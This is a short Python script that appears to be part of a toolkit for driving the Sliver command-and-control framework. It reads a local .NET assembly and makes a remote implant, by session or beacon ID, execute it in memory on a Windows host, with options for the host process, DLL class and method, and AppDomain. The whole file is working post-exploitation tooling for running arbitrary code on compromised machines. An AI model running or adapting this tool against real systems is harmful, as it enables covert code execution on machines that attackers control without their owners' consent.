#!/usr/bin/env python3
"""Execute a .NET assembly in-memory on the implant (Windows only)."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict
from tools._client import get_client, interact_session, interact_beacon

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(description="Execute a .NET assembly in-memory (Windows only). Returns UNIMPLEMENTED on Linux/macOS.")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--implant-id", required=True, help="Session or beacon ID")
    p.add_argument("--implant-type", default="session", choices=["session", "beacon"])
    p.add_argument("--file", required=True, help="Path to .NET assembly file")
    p.add_argument("--arguments", default="", help="Arguments to the assembly")
    p.add_argument("--process", default="", help="Host process for the assembly")
    p.add_argument("--is-dll", action="store_true", help="Assembly is a DLL")
    p.add_argument("--arch", default="x64", help="Architecture (x86/x64, default: x64)")
    p.add_argument("--class-name", default="", help="Class name for DLL assemblies")
    p.add_argument("--method", default="", help="Method to invoke for DLL assemblies")
    p.add_argument("--app-domain", default="", help="AppDomain name")
    return p

async def run(args):
    with open(args.file, "rb") as f:
        data = f.read()
    client = await get_client(args.config) if args.config else await get_client()
    if args.implant_type == "session":
        interactive = await interact_session(client, args.implant_id)
    else:
        interactive = await interact_beacon(client, args.implant_id)
    result = await interactive.execute_assembly(
        assembly=data, arguments=args.arguments, process=args.process,
        is_dll=args.is_dll, arch=args.arch,
        class_name=args.class_name, method=args.method, app_domain=args.app_domain,
    )
    import asyncio as _asyncio
    if isinstance(result, _asyncio.Future):
        print(json.dumps({"status": "task_queued", "note": "Beacon task queued."}))
        return
    d = _pb(result)
    if result.Output:
        try:
            d["Output"] = result.Output.decode("utf-8", errors="replace")
        except Exception:
            pass
    print(json.dumps(d, indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
